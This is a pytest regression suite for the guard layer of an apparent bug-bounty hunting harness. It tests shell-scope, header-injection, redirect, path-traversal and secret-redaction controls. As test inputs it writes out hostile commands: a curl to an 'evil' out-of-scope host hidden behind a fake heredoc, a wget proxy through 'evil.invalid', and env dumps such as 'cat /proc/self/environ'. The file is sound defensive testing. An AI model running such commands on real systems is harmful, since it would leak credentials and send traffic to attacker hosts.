"""v0.8.2: extended red-team regression suite for audit escape/leak classes.

New fail-closed guard coverage beyond v081: CRLF header injection, curl
follow/proto-redir, wget proxy flag, fake-heredoc, browser action whitespace,
TLS redirect secret-strip set, identity-secret redaction registration, spill
path traversal, broker env-dump/exfil paths, and HTTP redirect header leakage
cross-host. Most tests are offline; the redirect case drives a local HTTP lab.
"""
from __future__ import annotations

import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

import pytest

from lasr.credential_broker import CredentialBroker, ToolCredential
from lasr.gate import ShellPolicy
from lasr.harness import HarnessAdapter, HarnessScopeError
from lasr.identities import IdentityJar
from lasr.output import OutputChokePoint
from lasr.policy import PolicyGate
from lasr.secret_hygiene import redact_secrets
from lasr.store import EventStore
from lasr.tls_fingerprint import SENSITIVE_REDIRECT_HEADERS
from lasr.tools import HuntScope

_IDENTIFY = ("X-Bug-Bounty", "ini-amin")


def _shell(command: str, *, scope_hosts: str = "http://127.0.0.1:8000"):
    scope = HuntScope.build(scope_hosts)
    return ShellPolicy().validate(command, scope, _IDENTIFY)


# -- GATE-1: header value injection ------------------------------------------


def test_crlf_header_and_atfile_header_are_rejected() -> None:
    crlf = _shell("curl -H 'X-A: b\r\nInjected: 1' http://127.0.0.1:8000/x")
    assert crlf.ok is False
    atfile = _shell("curl -H @headers.txt http://127.0.0.1:8000/x")
    assert atfile.ok is False


def test_curl_follow_flag_is_blocked() -> None:
    res = _shell("curl --follow http://127.0.0.1:8000/x")
    assert res.ok is False
    assert "--follow" in res.error


def test_curl_proto_redir_follow_is_blocked() -> None:
    res = _shell("curl --proto-redir http://127.0.0.1:8000/x")
    assert res.ok is False


# -- TOOLS-6: wget proxy flag -------------------------------------------------


def test_wget_http_proxy_flag_is_blocked() -> None:
    res = _shell("wget --http-proxy=http://evil.invalid:3128 http://127.0.0.1:8000/x")
    assert res.ok is False
    assert "http-proxy" in res.error


# -- TOOLS-3: fake heredoc cannot hide an out-of-scope call ------------------


def test_fake_heredoc_does_not_hide_out_of_scope_url() -> None:
    res = _shell('echo "x << EOF"\ncurl -sS http://out-of-scope.invalid/evil')
    assert res.ok is False
    assert "outside the hunt scope" in res.error


def test_fake_heredoc_inside_scope_is_allowed_but_normalized() -> None:
    res = _shell('echo "x << EOF"\ncurl -sS http://127.0.0.1:8000/health')
    assert res.ok is True
    assert "-q" in res.command


# -- GATE-7: browser action whitespace is normalized -------------------------


def test_browser_action_whitespace_still_hits_policy_path_deny() -> None:
    gate = PolicyGate({"http": {"deny_paths": ["/_admin"]}})
    for action in (" goto ", "GOTO", "Goto"):
        allowed, _msg, reasons = gate.check(
            "browser", {"action": action, "url": "http://127.0.0.1:8000/_admin"})
        assert allowed is False, f"action {action!r} bypassed deny_paths"
        assert any("denied by policy" in r for r in reasons)


# -- SEC-2: TLS redirect strip set is complete --------------------------------


def test_tls_redirect_strip_set_covers_secret_header_families() -> None:
    for name in ("authorization", "proxy-authorization", "cookie", "set-cookie",
                 "x-api-key", "x-auth-token", "x-access-token",
                 "x-session-token", "x-csrf-token", "x-xsrf-token"):
        assert name in SENSITIVE_REDIRECT_HEADERS, name


# -- SEC-3: identity secrets are registered and never echoed in plaintext -----


def test_identity_secrets_registered_for_redaction(tmp_path: Path) -> None:
    secret_value = "super-secret-cookie-value-01"
    path = tmp_path / "id.json"
    path.write_text(json.dumps({
        "identities": {
            "alice": {
                "headers": {"X-Role": "user"},
                "cookies": {"session_token": secret_value},
            },
        },
    }), encoding="utf-8")
    jar = IdentityJar.load(path, jar_path=tmp_path / "jars.json")
    try:
        echoed = redact_secrets(f"target page leaked session={secret_value}")
        assert secret_value not in echoed
        assert "[REDACTED]" in echoed
    finally:
        jar.close()
    # closing unregisters secrets from the global redaction set
    assert jar._registered_redaction == {}


# -- REP-1: spill path traversal stays blocked ---------------------------------


def test_spill_rejects_path_traversal_and_symlink_dir(tmp_path: Path) -> None:
    ws = tmp_path / "ws"
    ws.mkdir(parents=True)
    choke = OutputChokePoint(str(ws))
    res = choke.spill(b"payload", name="../escape.json")
    assert res["skipped"] is True and res["reason"] == "invalid_spill_name"
    assert not (tmp_path / "escape.json").exists()

    outside = tmp_path / "outside"
    outside.mkdir()
    linked_root = tmp_path / "ws-linked"
    linked_root.mkdir()
    # The REP-1 shape: workspace/spill itself is a symlink to another dir.
    (linked_root / "spill").symlink_to(outside, target_is_directory=True)
    linked = OutputChokePoint(str(linked_root))
    res2 = linked.spill(b"data", name="ok.json")
    assert res2["skipped"] is True
    assert res2["reason"] == "invalid_spill_dir"


# -- SEC-4: broker refuses env dump/proc-environ paths ------------------------


def _broker() -> CredentialBroker:
    return CredentialBroker(
        credentials=[ToolCredential(
            name="shodan", env_var="SHODAN_API_KEY",
            tools=("curl", "shodan"), value="sekrit-12345")], env={})


def test_broker_never_injects_secrets_into_env_dump_paths() -> None:
    broker = _broker()
    for cmd in ("cat /proc/thread-self/environ",
                "cat /proc/self/./environ",
                "cat /proc/self/environ",
                "env", "printenv"):
        injected, names = broker.env_for_shell_command(cmd)
        assert injected == {} and names == [], cmd


def test_broker_injects_only_into_whitelisted_tools() -> None:
    injected, names = _broker().env_for_shell_command(
        "curl -sS http://127.0.0.1:8000/x")
    assert injected == {"SHODAN_API_KEY": "sekrit-12345"}
    assert names == ["SHODAN_API_KEY"]


# -- SEC-1 / NET-1: redirect never forwards secrets cross-host -----------------


class _RedirectLab:
    """HTTP lab that redirects to *localhost* (different literal host)."""

    def __init__(self) -> None:
        self.seen_secret = False

        lab = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *args: Any) -> None:
                return None

            def do_GET(self) -> None:
                if self.path == "/start":
                    target = f"http://localhost:{self.server.server_address[1]}/private"
                    self.send_response(302)
                    self.send_header("Location", target)
                    self.send_header("Content-Length", "0")
                    self.end_headers()
                    return
                if self.path == "/private":
                    lab.seen_secret = bool(self.headers.get("Authorization"))
                    body = b"private"
                    self.send_response(200)
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)
                    return
                self.send_response(404)
                self.end_headers()

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = self.server.server_address[1]
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)

    def __enter__(self) -> "_RedirectLab":
        self.thread.start()
        return self

    def __exit__(self, *exc: Any) -> None:
        self.server.shutdown()
        self.server.server_close()


def test_observe_http_out_of_scope_redirect_never_sends_auth(tmp_path: Path) -> None:
    with _RedirectLab() as lab:
        store = EventStore(tmp_path / "db.db")
        adapter = HarnessAdapter(store)
        try:
            base = f"http://127.0.0.1:{lab.port}"
            created = adapter.create_run(
                run_id="redir-lab", target=base, scope=[base],
                auto_claim_worker="w1")
            token = created["auto_claimed"]["claim_token"]
            with pytest.raises(HarnessScopeError):
                adapter.observe_http(
                    run_id="redir-lab", intent_id="explore-1", worker_id="w1",
                    claim_token=token,
                    url=f"{base}/start",
                    headers={"Authorization": "Bearer MAGIC-SECRET-123"},
                    idempotency_key="redir-key-01")
            # The 302 target was never reached with the secret header.
            assert lab.seen_secret is False
        finally:
            adapter.close()
            store.close()


class _SameHostRedirectLab:
    """HTTP lab whose redirect stays on the exact same host as scope allows."""

    def __init__(self) -> None:
        self.seen_auth = ""
        lab = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *args: Any) -> None:
                return None

            def do_GET(self) -> None:
                if self.path == "/a":
                    self.send_response(302)
                    self.send_header("Location", "/b")
                    self.send_header("Content-Length", "0")
                    self.end_headers()
                    return
                if self.path == "/b":
                    lab.seen_auth = str(self.headers.get("Authorization") or "")
                    body = b"ok"
                    self.send_response(200)
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)
                    return
                self.send_response(404)
                self.end_headers()

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = self.server.server_address[1]
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)

    def __enter__(self) -> "_SameHostRedirectLab":
        self.thread.start()
        return self

    def __exit__(self, *exc: Any) -> None:
        self.server.shutdown()
        self.server.server_close()


def test_observe_http_same_host_redirect_is_followed_without_leaking_elsewhere(
    tmp_path: Path,
) -> None:
    with _SameHostRedirectLab() as lab:
        store = EventStore(tmp_path / "samehost.db")
        adapter = HarnessAdapter(store)
        try:
            base = f"http://127.0.0.1:{lab.port}"
            created = adapter.create_run(
                run_id="samehost-run", target=base, scope=[base],
                auto_claim_worker="w1")
            token = created["auto_claimed"]["claim_token"]
            obs = adapter.observe_http(
                run_id="samehost-run", intent_id="explore-1", worker_id="w1",
                claim_token=token, url=f"{base}/a",
                headers={"Authorization": "Bearer same-host-secret"},
                idempotency_key="samehost-key-01")
            assert obs["http_status"] == 200
            assert lab.seen_auth == "Bearer same-host-secret"
        finally:
            adapter.close()
            store.close()


# -- GATE-6: method detection honors wget --method ----------------------------


def test_wget_method_delete_flag_reaches_policy_deny_methods() -> None:
    gate = PolicyGate({"http": {"deny_methods": ["DELETE"]}})
    allowed, _msg, reasons = gate.check(
        "shell", {"command": "wget --method=DELETE http://127.0.0.1:8000/x"})
    assert allowed is False
    assert any("DELETE is denied by policy" in r for r in reasons)


def test_wget_non_delete_methods_are_still_allowed() -> None:
    gate = PolicyGate({"http": {"deny_methods": ["DELETE"]}})
    allowed, _msg, reasons = gate.check(
        "shell", {"command": "wget http://127.0.0.1:8000/x"})
    assert allowed is True, reasons
